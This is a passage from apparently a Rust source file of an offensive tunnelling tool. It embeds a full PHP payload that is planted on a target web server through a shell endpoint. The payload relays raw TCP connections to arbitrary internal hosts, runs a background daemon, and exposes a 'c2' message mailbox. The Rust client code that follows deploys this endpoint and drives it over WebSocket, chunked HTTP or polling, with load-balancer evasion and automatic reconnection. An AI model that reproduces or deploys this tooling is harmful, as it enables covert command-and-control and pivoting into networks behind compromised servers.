  $dsw_mesh=@json_decode((string)@file_get_contents($dsw_mesh_cfg),true);
  if(is_array($dsw_mesh) && isset($dsw_mesh['secret']) && is_string($dsw_mesh['secret']) && $dsw_mesh['secret']!==''){
    $dsw_from=isset($_SERVER['HTTP_X_DSW_MESH_FROM'])?trim((string)$_SERVER['HTTP_X_DSW_MESH_FROM']):'';
    if($dsw_from!==''){
      $mts=isset($_SERVER['HTTP_X_DSW_MESH_TS'])?(string)$_SERVER['HTTP_X_DSW_MESH_TS']:'';
      $msig=isset($_SERVER['HTTP_X_DSW_MESH_SIG'])?(string)$_SERVER['HTTP_X_DSW_MESH_SIG']:'';
      $muri=isset($_SERVER['REQUEST_URI'])?(string)$_SERVER['REQUEST_URI']:'';
      $mmethod=isset($_SERVER['REQUEST_METHOD'])?strtoupper((string)$_SERVER['REQUEST_METHOD']):'GET';
      $mexp=hash_hmac('sha256',$mmethod."\n".$muri."\n".$mts."\n".$dsw_from,$dsw_mesh['secret']);
      if(!preg_match('/^\d+$/',$mts) || abs(time()-(int)$mts)>300 || !hash_equals($mexp,$msig)){http_response_code(403);header('Content-Type: text/plain');echo 'MESH_AUTH_FAIL';exit;}
    }
    $dsw_owner=isset($_SERVER['HTTP_X_DSW_MESH_NODE'])?trim((string)$_SERVER['HTTP_X_DSW_MESH_NODE']):'';
    if($dsw_owner!=='' && $dsw_owner!==$dsw_mesh_node){
      $dsw_peers=isset($dsw_mesh['peers']) && is_array($dsw_mesh['peers'])?$dsw_mesh['peers']:array();
      $dsw_peer=isset($dsw_peers[$dsw_owner]) && is_string($dsw_peers[$dsw_owner])?trim($dsw_peers[$dsw_owner]):'';
      if($dsw_peer===''){header('X-DSW-Mesh-Node: '.$dsw_mesh_node);http_response_code(502);header('Content-Type: text/plain');echo 'MESH_PEER_UNAVAILABLE';exit;}
      dsw_mesh_forward($dsw_peer,$dsw_mesh_node,$dsw_mesh['secret'],$dsw_owner);
      exit;
    }
    header('X-DSW-Mesh-Node: '.$dsw_mesh_node);
  }
}
if($dsw_op==='ping'){header('Content-Type: application/json');echo json_encode(array('ok'=>true,'php'=>PHP_VERSION,'sapi'=>PHP_SAPI));exit;}
if($dsw_op==='start'){header('Content-Type: application/json');echo json_encode(dsw_ensure_daemon($dsw_base));exit;}
if($dsw_op==='resolve'){header('Content-Type: application/json');$host=isset($_GET['host'])?trim((string)$_GET['host']):'';if($host==='' || strlen($host)>253 || preg_match('/[\s\x00-\x1f]/',$host)){echo json_encode(array('ok'=>false,'error'=>'bad host'));exit;}$ips=array();$v4=@gethostbynamel($host);if(is_array($v4)){foreach($v4 as $ip){if(filter_var($ip,FILTER_VALIDATE_IP,FILTER_FLAG_IPV4))$ips[$ip]=true;}}$aaaa=@dns_get_record($host,DNS_AAAA);if(is_array($aaaa)){foreach($aaaa as $rec){if(isset($rec['ipv6']) && filter_var($rec['ipv6'],FILTER_VALIDATE_IP,FILTER_FLAG_IPV6))$ips[$rec['ipv6']]=true;}}if(filter_var($host,FILTER_VALIDATE_IP)){$ips[$host]=true;}echo json_encode(array('ok'=>true,'ips'=>array_keys($ips)));exit;}
if($dsw_op==='probe_stream'){@ini_set('output_buffering','0');@ini_set('zlib.output_compression','0');while(ob_get_level()>0){@ob_end_flush();}ob_implicit_flush(true);header('Content-Type: application/octet-stream');echo "DSW_PROBE:0\n";@flush();usleep(150000);echo "DSW_PROBE:1\n";@flush();exit;}
if($dsw_op==='push'){header('Content-Type: application/json');if(($_SERVER['REQUEST_METHOD']??'')!=='POST'){echo json_encode(array('ok'=>false,'error'=>'POST required'));exit;}$raw=@file_get_contents('php://input');if($raw===false)$raw='';if(strlen($raw)>1048576){echo json_encode(array('ok'=>false,'error'=>'too large'));exit;}$ok=dsw_qwrite($dsw_base.'.q',$raw);echo json_encode(array('ok'=>$ok,'bytes'=>strlen($raw)));exit;}
if($dsw_op==='stop'){header('Content-Type: application/json');@file_put_contents($dsw_base.'.stop','1');echo json_encode(array('ok'=>true));exit;}
if($dsw_op==='destroy'){header('Content-Type: application/json');$had=@file_exists($dsw_base.'.daemon');if($had){@file_put_contents($dsw_base.'.daemon.stop','1');for($i=0;$i<20;$i++){if(!@file_exists($dsw_base.'.daemon'))break;usleep(20000);}}@unlink($dsw_base.'.daemon');@unlink($dsw_base.'.daemon.lock');@unlink($dsw_base.'.q');@unlink($dsw_base.'.stop');@unlink($dsw_base.'.mailbox');@unlink($dsw_base.'.mailbox.tmp');@unlink($dsw_base.'.mailbox.lock');echo json_encode(array('ok'=>true));exit;}
if($dsw_op==='c2_put'){header('Content-Type: application/json');if(($_SERVER['REQUEST_METHOD']??'')!=='POST'){echo json_encode(array('ok'=>false,'error'=>'POST required'));exit;}$raw=@file_get_contents('php://input');if($raw===false || strlen($raw)===0){echo json_encode(array('ok'=>false,'error'=>'empty message'));exit;}if(strlen($raw)>262144){echo json_encode(array('ok'=>false,'error'=>'too large'));exit;}$fp=@fopen($dsw_base.'.mailbox.lock','c');if(!$fp || !@flock($fp,LOCK_EX)){if($fp)@fclose($fp);echo json_encode(array('ok'=>false,'error'=>'lock failed'));exit;}$state=dsw_c2_load($dsw_base);$next=$state[0];$msgs=$state[1];$id=$next;$next++;$msgs[]=array('id'=>$id,'ts'=>time(),'data'=>base64_encode($raw));$bytes=0;foreach($msgs as $m)$bytes+=(int)(strlen($m['data'])*3/4);while(count($msgs)>64 || $bytes>1048576){$old=array_shift($msgs);$bytes+=(int)(strlen($old['data'])*3/4)*-1;}$ok=dsw_c2_save($dsw_base,$next,$msgs);@flock($fp,LOCK_UN);@fclose($fp);echo json_encode(array('ok'=>$ok,'id'=>$id,'count'=>count($msgs)));exit;}
if($dsw_op==='c2_get'){header('Content-Type: application/json');$after=isset($_GET['after'])?(int)$_GET['after']:0;if($after<0)$after=0;$limit=isset($_GET['limit'])?(int)$_GET['limit']:16;if($limit<1)$limit=1;if($limit>64)$limit=64;$fp=@fopen($dsw_base.'.mailbox.lock','c');if(!$fp || !@flock($fp,LOCK_EX)){if($fp)@fclose($fp);echo json_encode(array('ok'=>false,'error'=>'lock failed'));exit;}$state=dsw_c2_load($dsw_base);$next=$state[0];$msgs=$state[1];$out=array();foreach($msgs as $m){if($m['id']>$after){$out[]=array('id'=>$m['id'],'data'=>$m['data']);if(count($out)>=$limit)break;}}dsw_c2_save($dsw_base,$next,$msgs);@flock($fp,LOCK_UN);@fclose($fp);echo json_encode(array('ok'=>true,'messages'=>$out,'next'=>$next));exit;}
if($dsw_op==='c2_clear'){header('Content-Type: application/json');$fp=@fopen($dsw_base.'.mailbox.lock','c');if(!$fp || !@flock($fp,LOCK_EX)){if($fp)@fclose($fp);echo json_encode(array('ok'=>false,'error'=>'lock failed'));exit;}$state=dsw_c2_load($dsw_base);$ok=dsw_c2_save($dsw_base,$state[0],array());@flock($fp,LOCK_UN);@fclose($fp);echo json_encode(array('ok'=>$ok));exit;}
if($dsw_op!=='pull'){http_response_code(400);echo 'BAD_OP';exit;}
@unlink($dsw_base.'.stop');
$max_ms=isset($_GET['max_ms'])?(int)$_GET['max_ms']:15000;
if($max_ms<200)$max_ms=200; if($max_ms>30000)$max_ms=30000;
$cursor=isset($_GET['cursor'])?(int)$_GET['cursor']:0; if($cursor<0)$cursor=0;
@ini_set('output_buffering','0');@ini_set('zlib.output_compression','0');
while(ob_get_level()>0){@ob_end_flush();}
ob_implicit_flush(true);
$dinfo=dsw_daemon_info($dsw_base);
if($dinfo){
  $dsock=@stream_socket_client('tcp://127.0.0.1:'.(int)$dinfo['port'],$den,$des,1.0);
  if(!$dsock){http_response_code(503);header('Content-Type: text/plain');echo 'DAEMON_UNAVAILABLE';exit;}
  @stream_set_timeout($dsock,2);
  @fwrite($dsock,"PULL ".$dinfo['token'].' '.$cursor."\n");
  $line=@fgets($dsock,128);
  if(!is_string($line) || trim($line)!=='OK'){
    @fclose($dsock);http_response_code(409);header('Content-Type: text/plain');echo 'DAEMON_CURSOR_ERR';exit;
  }
  @stream_set_blocking($dsock,false);
  header('Content-Type: application/octet-stream');
  $deadline=microtime(true)+($max_ms/1000.0);
  while(microtime(true)<$deadline){
    if(@file_exists($dsw_base.'.stop')) break;
    if(connection_aborted()) break;
    $r=array($dsock);$w=null;$e=null;
    $n=@stream_select($r,$w,$e,0,20000);
    if($n===false) break;
    if($n>0){
      $chunk=@fread($dsock,65536);
      if($chunk==='' || $chunk===false){if(@feof($dsock))break;}
      else{echo $chunk;@flush();}
    }
  }
  @fclose($dsock);
  exit;
}
header('Content-Type: application/octet-stream');
$deadline=microtime(true)+($max_ms/1000.0);
$max_frame=16384; $streams=array(); $inbuf=''; $out=''; $saw_open=false;
while(microtime(true)<$deadline){
  if(@file_exists($dsw_base.'.stop')){break;}
  $data=dsw_qtake($dsw_base.'.q');
  if($inbuf!==''){$data=$inbuf.$data;$inbuf='';}
  $off=0;$len=strlen($data);
  while($len-$off>=24){
    if(ord($data[$off])!==1){$off=$len;break;}
    $type=ord($data[$off+1]);
    $tid=substr($data,$off+4,8);
    $h=unpack('Nsid/Nseq/Nplen',substr($data,$off+12,12));
    $plen=$h['plen'];
    if($plen>65536 || $off+24+$plen>$len) break;
    $payload=substr($data,$off+24,$plen);
    $off+=24+$plen;
    $sid=$h['sid'];
    if($type===7){$out.=dsw_enc($tid,7,0,0,'');continue;}
    if($type===1){
      $saw_open=true;
      if(isset($streams[$sid]) || $plen<4){$out.=dsw_enc($tid,6,$sid,0,'');continue;}
      $pw=unpack('N',substr($payload,0,4))[1];
      $target=trim(substr($payload,4));
      if($target==='' || preg_match('/[\s\x00-\x1f]/',$target)){$out.=dsw_enc($tid,6,$sid,0,'');continue;}
      $errno=0;$errstr='';
      $sock=@stream_socket_client('tcp://'.$target,$errno,$errstr,5.0,STREAM_CLIENT_CONNECT);
      if(!$sock){$out.=dsw_enc($tid,6,$sid,0,'');continue;}
      @stream_set_blocking($sock,false);
      $streams[$sid]=array('sock'=>$sock,'tid'=>$tid,'seq'=>0,'send_window'=>$pw,'out'=>'','client_fin'=>false,'target_fin'=>false,'shut'=>false);
      $out.=dsw_enc($tid,2,$sid,0,pack('N',262144));
      continue;
    }
    if(!isset($streams[$sid])) continue;
    if($type===3){$streams[$sid]['out'].=$payload;}
    elseif($type===4){if($plen===4){$delta=unpack('N',$payload)[1];$streams[$sid]['send_window']+=$delta;}}
    elseif($type===5){$streams[$sid]['client_fin']=true;}
    elseif($type===6){@fclose($streams[$sid]['sock']);unset($streams[$sid]);}
  }
  if($off<$len)$inbuf=substr($data,$off);
  foreach($streams as $sid=>$st){
    if(!isset($streams[$sid])) continue;
    if($streams[$sid]['out']!==''){
      $n=@fwrite($streams[$sid]['sock'],$streams[$sid]['out']);
      if($n===false){$out.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');@fclose($streams[$sid]['sock']);unset($streams[$sid]);continue;}
      if($n>0)$streams[$sid]['out']=substr($streams[$sid]['out'],$n);
    }
    if($streams[$sid]['client_fin'] && $streams[$sid]['out']==='' && !$streams[$sid]['shut']){
      @stream_socket_shutdown($streams[$sid]['sock'],STREAM_SHUT_WR);
      $streams[$sid]['shut']=true;
    }
  }
  $read=array();$write=array();
  foreach($streams as $sid=>$st){
    if(!$st['target_fin'] && $st['send_window']>0)$read[]=$st['sock'];
    if($st['out']!=='')$write[]=$st['sock'];
  }
  if($read || $write){
    $except=null;
    $changed=@stream_select($read,$write,$except,0,20000);
    if($changed!==false && $changed>0){
      foreach($read as $sock){
        foreach($streams as $sid=>$st){
          if($st['sock']!==$sock) continue;
          $want=min($max_frame,$st['send_window']);
          $chunk=@fread($sock,$want);
          if($chunk==='' || $chunk===false){
            if(@feof($sock) && !$streams[$sid]['target_fin']){
              $out.=dsw_enc($streams[$sid]['tid'],5,$sid,$streams[$sid]['seq']++,'');
              $streams[$sid]['target_fin']=true;
            }
          } elseif(strlen($chunk)>0){
            $streams[$sid]['send_window']-=strlen($chunk);
            $out.=dsw_enc($streams[$sid]['tid'],3,$sid,$streams[$sid]['seq']++,$chunk);
          }
          break;
        }
      }
      foreach($write as $sock){
        foreach($streams as $sid=>$st){
          if($st['sock']!==$sock) continue;
          if($streams[$sid]['out']!==''){
            $n=@fwrite($sock,$streams[$sid]['out']);
            if($n===false){$out.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');@fclose($sock);unset($streams[$sid]);}
            elseif($n>0)$streams[$sid]['out']=substr($streams[$sid]['out'],$n);
          }
          break;
        }
      }
    }
  } else { usleep(15000); }
  foreach($streams as $sid=>$st){
    if($st['target_fin'] && $st['client_fin'] && $st['out']===''){
      @fclose($st['sock']); unset($streams[$sid]);
    }
  }
  dsw_flush_out($out);
  if($saw_open && count($streams)===0){ break; }
}
foreach($streams as $st){ @fclose($st['sock']); }
@flush();
exit;"##;

/// 生成自包含 PHP 隧道端点载荷（令牌只以 SHA-256 哈希形式出现）。
pub fn build_php_payload(token: &str) -> String {
    let token_hash = crate::policy::sha256_hex(token);
    PHP_TUNNEL_TEMPLATE.replace("__TOKEN_HASH__", &token_hash)
}

/// 从 Shell endpoint 派生同目录端点 URL（去掉原查询串与 fragment）。
pub fn derive_endpoint_url(shell_endpoint: &str, filename: &str) -> Result<String, String> {
    let mut url =
        url::Url::parse(shell_endpoint).map_err(|error| format!("Shell endpoint 非法：{error}"))?;
    let path = url.path().to_string();
    let parent = match path.rfind('/') {
        Some(0) | None => "",
        Some(index) => &path[..index],
    };
    url.set_path(&format!("{parent}/{filename}"));
    url.set_query(None);
    url.set_fragment(None);
    Ok(url.to_string())
}

/// 载体请求/连接轮换统计快照。
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CarrierMetricsSnapshot {
    pub requests: u64,
    pub failures: u64,
    pub consecutive_failures: u64,
    pub pull_windows: u64,
    pub rollovers: u64,
    pub rebinds: u64,
    pub last_latency_ms: u64,
}

#[derive(Debug, Default)]
struct CarrierMetrics {
    requests: AtomicU64,
    failures: AtomicU64,
    consecutive_failures: AtomicU64,
    pull_windows: AtomicU64,
    rollovers: AtomicU64,
    rebinds: AtomicU64,
    last_latency_ms: AtomicU64,
}

impl CarrierMetrics {
    fn begin(&self) {
        self.requests.fetch_add(1, Ordering::Relaxed);
    }

    fn ok(&self, latency_ms: u64) {
        self.consecutive_failures.store(0, Ordering::SeqCst);
        self.last_latency_ms.store(latency_ms, Ordering::Relaxed);
    }

    fn fail(&self) {
        self.failures.fetch_add(1, Ordering::Relaxed);
        self.consecutive_failures.fetch_add(1, Ordering::SeqCst);
    }

    fn begin_pull_window(&self, persistent: bool) {
        let previous = self.pull_windows.fetch_add(1, Ordering::Relaxed);
        if persistent && previous > 0 {
            self.rollovers.fetch_add(1, Ordering::Relaxed);
        }
    }

    fn ws_rollover(&self) {
        self.rollovers.fetch_add(1, Ordering::Relaxed);
    }

    fn rebind(&self) {
        self.rebinds.fetch_add(1, Ordering::Relaxed);
    }

    fn snapshot(&self) -> CarrierMetricsSnapshot {
        CarrierMetricsSnapshot {
            requests: self.requests.load(Ordering::Relaxed),
            failures: self.failures.load(Ordering::Relaxed),
            consecutive_failures: self.consecutive_failures.load(Ordering::SeqCst),
            pull_windows: self.pull_windows.load(Ordering::Relaxed),
            rollovers: self.rollovers.load(Ordering::Relaxed),
            rebinds: self.rebinds.load(Ordering::Relaxed),
            last_latency_ms: self.last_latency_ms.load(Ordering::Relaxed),
        }
    }
}

/// 载体健康检查结果（`tunnel_carrier_health` 返回体）。
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CarrierHealth {
    /// 综合健康：ping 成功、连续失败 < 3，且 WebSocket 未意外关闭。
    pub healthy: bool,
    pub ok: bool,
    pub latency_ms: u64,
    /// `dual_channel` / `short_poll` / `full_duplex`
    pub mode: &'static str,
    pub persistent: bool,
    pub full_duplex: bool,
    /// 是否使用 HTTP/1.1 分块双向流（HalfDuplexChunked）载体。
    pub half_duplex_chunked: bool,
    pub short_poll: bool,
    /// 仅 WebSocket 全双工模式有值：底层 WS 会话是否已关闭。
    pub ws_closed: Option<bool>,
    pub affinity: super::lb::LbAffinitySnapshot,
    pub metrics: CarrierMetricsSnapshot,
    /// 当前主动 Rollover 间隔（毫秒；0 表示关闭）。
    pub rollover_interval_ms: u64,
    /// 是否启用客户端默认的一次性操作自动重绑策略。
    pub auto_rebind: bool,
    /// LB 节点失联 / 常驻状态丢失诊断（`None` 表示正常）。
    pub instance_lost: Option<super::lb::LbInstanceLost>,
    pub error: Option<String>,
    pub checked_at: u64,
}

/// 载体重绑（新实例重建）结果。
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CarrierRebindReport {
    pub probe: CarrierProbe,
    pub decision: CarrierDecision,
    pub persistent: bool,
    pub full_duplex: bool,
    pub short_poll: bool,
    pub affinity: super::lb::LbAffinitySnapshot,
    pub metrics: CarrierMetricsSnapshot,
}

/// 目标端点上的 HTTP 载体客户端（只依赖 endpoint/token，可跨线程克隆）。
#[derive(Clone)]
pub struct PhpCarrierClient {
    endpoint_url: String,
    token: String,
    client: reqwest::blocking::Client,
    /// 是否已启用常驻 PHP 端点（daemon 模式）。
    persistent: Arc<AtomicBool>,
    /// 常驻模式下服务端 outbox 的绝对字节游标（最后已处理完整帧的末尾偏移）。
    cursor: Arc<AtomicU64>,
    /// WebSocket FullDuplex 连接配置（从 AppSettings 提取）。
    ws_config: super::ws::WsConfig,
    /// 已建立的 WebSocket FullDuplex 会话（`Some` 时收发走全双工连接）。
    ws: Arc<Mutex<Option<Arc<super::ws::WsSession>>>>,
    /// 已建立的 HTTP/1.1 分块双向流会话（HalfDuplexChunked，`Some` 时启用）。
    http_duplex: Arc<Mutex<Option<Arc<super::http_stream::HttpDuplexSession>>>>,
    /// ShortPoll 降级标记：`pull_stream` 内部循环执行短窗口拉取。
    short_poll: Arc<AtomicBool>,
    /// ShortPoll/WebSocket 当前拉取循环的提前停止标记（`stop_pull` 唤醒）。
    pull_stop: Arc<AtomicBool>,
    /// LB 亲和：捕获并回带粘性 Cookie / 路由 Header。
    affinity: Arc<super::lb::LbAffinity>,
    /// 请求/拉取窗口/轮换/失败统计。
    metrics: Arc<CarrierMetrics>,
    /// 主动 Connection Rollover 间隔（毫秒；0 关闭）。
    rollover_interval_ms: Arc<AtomicU64>,
    /// 通道级默认自动重绑策略：对一次性操作（事务、C2 邮箱、域名解析）生效；
    /// 单项调用可用 `*_with_policy(..., Some(bool))` 强制覆盖。
    auto_rebind: Arc<AtomicBool>,
}

impl PhpCarrierClient {
    pub fn new(
        endpoint_url: impl Into<String>,
        token: impl Into<String>,
        settings: &AppSettings,
    ) -> Self {
        Self {
            endpoint_url: endpoint_url.into(),
            token: token.into(),
            client: crate::protocol::transport::build_client_without_cookie_store(settings),
            persistent: Arc::new(AtomicBool::new(false)),
            cursor: Arc::new(AtomicU64::new(0)),
            ws_config: super::ws::WsConfig::from_settings(settings),
            ws: Arc::new(Mutex::new(None)),
            http_duplex: Arc::new(Mutex::new(None)),
            short_poll: Arc::new(AtomicBool::new(false)),
            pull_stop: Arc::new(AtomicBool::new(false)),
            affinity: Arc::new(super::lb::LbAffinity::new()),
            metrics: Arc::new(CarrierMetrics::default()),
            rollover_interval_ms: Arc::new(AtomicU64::new(DEFAULT_ROLLOVER_INTERVAL_MS)),
            auto_rebind: Arc::new(AtomicBool::new(false)),
        }
    }

    fn affinity_get(
        &self,
        op: &str,
        extra: &[(&str, String)],
    ) -> reqwest::blocking::RequestBuilder {
        let builder = self
            .client
            .get(self.op_url(op, extra))
            .header(TUNNEL_TOKEN_HEADER, &self.token);
        self.apply_affinity(builder)
    }

    fn apply_affinity(
        &self,
        mut builder: reqwest::blocking::RequestBuilder,
    ) -> reqwest::blocking::RequestBuilder {
        for (name, value) in self.affinity.header_pairs() {
            builder = builder.header(name, value);
        }
        builder
    }

    fn capture_response_affinity(&self, response: &Response) -> Result<(), String> {
        match self.affinity.capture_response_checked(response.headers()) {
            Some(lost) => Err(lost.as_error()),
            None => Ok(()),
        }
    }

    /// 已判定实例失联时快速失败，避免继续重试制造错误风暴。
    fn ensure_not_instance_lost(&self) -> Result<(), String> {
        match self.affinity.instance_lost() {
            Some(lost) => Err(lost.as_error()),
            None => Ok(()),
        }
    }

    /// 是否启用跨 Pod Mesh Relay owner 头（`X-DSW-Mesh-Node`）捕获与回带（默认关闭）。
    pub fn set_mesh_relay_enabled(&self, enabled: bool) {
        self.affinity.set_mesh_relay_enabled(enabled);
    }

    pub fn mesh_relay_enabled(&self) -> bool {
        self.affinity.mesh_relay_enabled()
    }

    /// 设置通道级默认自动重绑策略（由 `tunnel_open(autoRebind=true)` 写入）。
    /// 对事务、C2 邮箱、域名解析等一次性操作生效；显式 `*_with_policy(Some(false))`
    /// 可在单次调用上覆盖关闭。
    pub fn set_auto_rebind_enabled(&self, enabled: bool) {
        self.auto_rebind.store(enabled, Ordering::SeqCst);
    }

    pub fn auto_rebind_enabled(&self) -> bool {
        self.auto_rebind.load(Ordering::SeqCst)
    }

    /// 一次性操作统一自动重绑执行器：`auto_rebind` 为 `None` 时遵循客户端默认策略，
    /// `Some(true)` 强制开启，`Some(false)` 强制关闭。仅当错误判定为 `INSTANCE_LOST`
    /// 或客户端已记录失联诊断时才重绑一次并重试操作。
    fn run_with_auto_rebind<T>(
        &self,
        auto_rebind: Option<bool>,
        op: impl Fn(&Self) -> Result<T, String>,
    ) -> Result<T, String> {
        match op(self) {
            Ok(value) => Ok(value),
            Err(error) => {
                let enabled = auto_rebind.unwrap_or_else(|| self.auto_rebind_enabled());
                if enabled
                    && (super::lb::is_instance_lost_error(&error) || self.instance_lost().is_some())
                {
                    self.rebind()?;
                    op(self)
                } else {
                    Err(error)
                }
            }
        }
    }

    /// 当前 LB 实例失联诊断（供上层/命令层查询）。
    pub fn instance_lost(&self) -> Option<super::lb::LbInstanceLost> {
        self.affinity.instance_lost()
    }

    /// 清除实例失联诊断（仅测试或人工重置后重新探测时使用）。
    pub fn clear_instance_lost(&self) -> Option<super::lb::LbInstanceLost> {
        self.affinity.clear_instance_lost()
    }

    /// 重绑新实例：清空旧 LB 亲和/身份 pin/失联诊断、关闭旧 WebSocket 会话、
    /// 重置游标与传输模式后，对当前端点 URL 重新探测并完成模式协商。
    ///
    /// 用于 LB 节点漂移或实例重建后（旧逻辑流已由上层清理）：若新实例仍提供
    /// 同路径端点（`tunnel_open` 部署的载体文件在新实例可访问），可直接恢复；
    /// 否则返回探测错误，需重新部署载体/新建隧道。该操作会重置载体现有状态。
    pub fn rebind(&self) -> Result<CarrierRebindReport, String> {
        if let Ok(mut guard) = self.ws.lock()
            && let Some(session) = guard.take()
        {
            session.close();
        }
        self.take_http_duplex_session();
        self.short_poll.store(false, Ordering::SeqCst);
        self.persistent.store(false, Ordering::SeqCst);
        self.cursor.store(0, Ordering::SeqCst);
        self.pull_stop.store(false, Ordering::SeqCst);
        self.affinity.reset();

        let mut probe = self.probe()?;
        let mut decision = super::carrier::select_carrier(&probe);
        if decision.mode == CarrierMode::FullDuplex && self.enable_full_duplex().is_err() {
            probe.upgrade_supported = false;
            decision = super::carrier::select_carrier(&probe);
        }
        if decision.mode == CarrierMode::HalfDuplexChunked
            && self.enable_half_duplex_chunked().is_err()
        {
            probe.request_streaming = false;
            probe.chunked_response_flush = false;
            decision = super::carrier::select_carrier(&probe);
        }
        if decision.mode == CarrierMode::ShortPoll {
            let _ = self.ensure_persistent();
            if !self.is_persistent() {
                return Err(
                    "新实例链路被缓冲且无法启用常驻模式，无法完成 ShortPoll 重绑".to_string(),
                );
            }
            self.set_short_poll(true);
        } else if !matches!(
            decision.mode,
            CarrierMode::FullDuplex | CarrierMode::HalfDuplexChunked
        ) {
            let _ = self.ensure_persistent();
        }
        self.metrics.rebind();
        Ok(CarrierRebindReport {
            probe,
            decision,
            persistent: self.is_persistent(),
            full_duplex: self.is_full_duplex(),
            short_poll: self.is_short_poll(),
            affinity: self.affinity.snapshot(),
            metrics: self.metrics.snapshot(),
        })
    }

    /// 当前 LB 亲和快照（粘性 Cookie / 路由头）。
    pub fn lb_affinity(&self) -> super::lb::LbAffinitySnapshot {
        self.affinity.snapshot()
    }

    fn ws_session(&self) -> Option<Arc<super::ws::WsSession>> {
        self.ws
            .lock()
            .ok()
            .and_then(|guard| guard.as_ref().cloned())
    }

    /// 当前是否使用 WebSocket FullDuplex 载体。
    pub fn is_full_duplex(&self) -> bool {
        self.ws_session().is_some()
    }

    /// 当前是否使用 ShortPoll 短轮询降级。
    pub fn is_short_poll(&self) -> bool {
        self.short_poll.load(Ordering::SeqCst)
    }

    /// 建立 WebSocket FullDuplex 连接并切换 `push_frames` / `pull_stream` 到全双工路径。
    pub fn enable_full_duplex(&self) -> Result<(), String> {
        let session = super::ws::WsSession::connect(
            &self.endpoint_url,
            &self.token,
            &self.ws_config,
            &self.affinity,
        )?;
        self.take_http_duplex_session();
        *self
            .ws
            .lock()
            .map_err(|_| "WebSocket 状态锁异常".to_string())? = Some(session);
        self.short_poll.store(false, Ordering::SeqCst);
        Ok(())
    }

    fn http_duplex_session(&self) -> Option<Arc<super::http_stream::HttpDuplexSession>> {
        self.http_duplex
            .lock()
            .ok()
            .and_then(|guard| guard.as_ref().cloned())
    }

    fn take_http_duplex_session(&self) -> Option<Arc<super::http_stream::HttpDuplexSession>> {
        self.http_duplex
            .lock()
            .ok()
            .and_then(|mut guard| guard.take())
    }

    /// 当前是否使用 HTTP/1.1 分块双向流（HalfDuplexChunked）载体。
    pub fn is_half_duplex_chunked(&self) -> bool {
        self.http_duplex_session().is_some()
    }

    /// 建立 HTTP/1.1 分块双向流会话并切换 `push_frames` / `pull_stream` 到该路径。
    pub fn enable_half_duplex_chunked(&self) -> Result<(), String> {
        let session = super::http_stream::HttpDuplexSession::connect(
            &self.endpoint_url,
            &self.token,
            &self.ws_config,
            &self.affinity,
        )?;
        if let Ok(mut guard) = self.ws.lock()
            && let Some(old) = guard.take()
        {
            old.close();
        }
        *self
            .http_duplex
            .lock()
            .map_err(|_| "HTTP 分块流状态锁异常".to_string())? = Some(session);
        self.short_poll.store(false, Ordering::SeqCst);
        Ok(())
    }

    /// 启用/关闭 ShortPoll 降级（部署器在探测到反代强制缓冲时开启）。
    pub fn set_short_poll(&self, enabled: bool) {
        self.short_poll.store(enabled, Ordering::SeqCst);
    }

    /// 设置主动 Connection Rollover 间隔（毫秒；0 关闭；非 0 钳制到 200–30000ms）。
    pub fn set_rollover_interval_ms(&self, ms: u64) {
        let normalized = if ms == 0 {
            0
        } else {
            ms.clamp(MIN_ROLLOVER_INTERVAL_MS, MAX_PULL_WINDOW_MS)
        };
        self.rollover_interval_ms
            .store(normalized, Ordering::SeqCst);
    }

    pub fn rollover_interval_ms(&self) -> u64 {
        self.rollover_interval_ms.load(Ordering::SeqCst)
    }

    /// 当前载体统计快照（请求/失败/拉取窗口/轮换）。
    pub fn carrier_metrics(&self) -> CarrierMetricsSnapshot {
        self.metrics.snapshot()
    }

    /// 主动健康检查：实测 ping 延迟、模式、WebSocket 存活、LB 亲和与轮换/失败统计。
    pub fn health_check(&self) -> CarrierHealth {
        let started = Instant::now();
        let ping_result = self.ping();
        let latency_ms = started.elapsed().as_millis() as u64;
        let full_duplex = self.is_full_duplex();
        let half_duplex_chunked = self.is_half_duplex_chunked();
        let short_poll = self.is_short_poll();
        let ws_closed = self.ws_session().map(|session| session.is_closed());
        let metrics = self.metrics.snapshot();
        let ok = ping_result.is_ok();
        let mut healthy = ok && metrics.consecutive_failures < 3;
        if full_duplex && ws_closed == Some(true) {
            healthy = false;
        }
        let mode = if full_duplex {
            "full_duplex"
        } else if half_duplex_chunked {
            "half_duplex_chunked"
        } else if short_poll {
            "short_poll"
        } else {
            "dual_channel"
        };
        CarrierHealth {
            healthy,
            ok,
            latency_ms,
            mode,
            persistent: self.is_persistent(),
            full_duplex,
            half_duplex_chunked,
            short_poll,
            ws_closed,
            affinity: self.affinity.snapshot(),
            metrics,
            rollover_interval_ms: self.rollover_interval_ms(),
            auto_rebind: self.auto_rebind_enabled(),
            instance_lost: self.affinity.instance_lost(),
            error: ping_result.err(),
            checked_at: chrono::Utc::now().timestamp().max(0) as u64,
        }
    }

    /// 启用常驻 PHP 端点（`?op=start` 拉起后台 CLI daemon）。
    /// 返回是否处于常驻模式；失败时保持旧版每请求载体路径（`false`）。
    pub fn ensure_persistent(&self) -> bool {
        if self.is_full_duplex() {
            return false;
        }
        if self.ensure_not_instance_lost().is_err() {
            self.persistent.store(false, Ordering::SeqCst);
            return false;
        }
        let response = self
            .affinity_get("start", &[])
            .timeout(Duration::from_secs(10))
            .send();
        let ok = match response {
            Ok(response) => {
                if self.capture_response_affinity(&response).is_err() {
                    self.persistent.store(false, Ordering::SeqCst);
                    return false;
                }
                match Self::read_json(response, "start") {
                    Ok(value) if value.get("persistent") == Some(&Value::Bool(true)) => {
                        if value.get("fresh") == Some(&Value::Bool(true)) {
                            self.cursor.store(0, Ordering::SeqCst);
                        }
                        true
                    }
                    _ => false,
                }
            }
            Err(_) => false,
        };
        self.persistent.store(ok, Ordering::SeqCst);
        ok
    }

    pub fn is_persistent(&self) -> bool {
        self.persistent.load(Ordering::SeqCst)
    }

    pub fn endpoint_url(&self) -> &str {
        &self.endpoint_url
    }

    /// 该载体所属隧道的 8 字节 wire id（与部署令牌绑定）。
    pub fn wire_id(&self) -> [u8; 8] {
        super::wire_id(&self.token)
    }

    fn op_url(&self, op: &str, extra: &[(&str, String)]) -> String {
        match url::Url::parse(&self.endpoint_url) {
            Ok(mut url) => {
                {
                    let mut pairs = url.query_pairs_mut();
                    pairs.append_pair("op", op);
                    for (key, value) in extra {
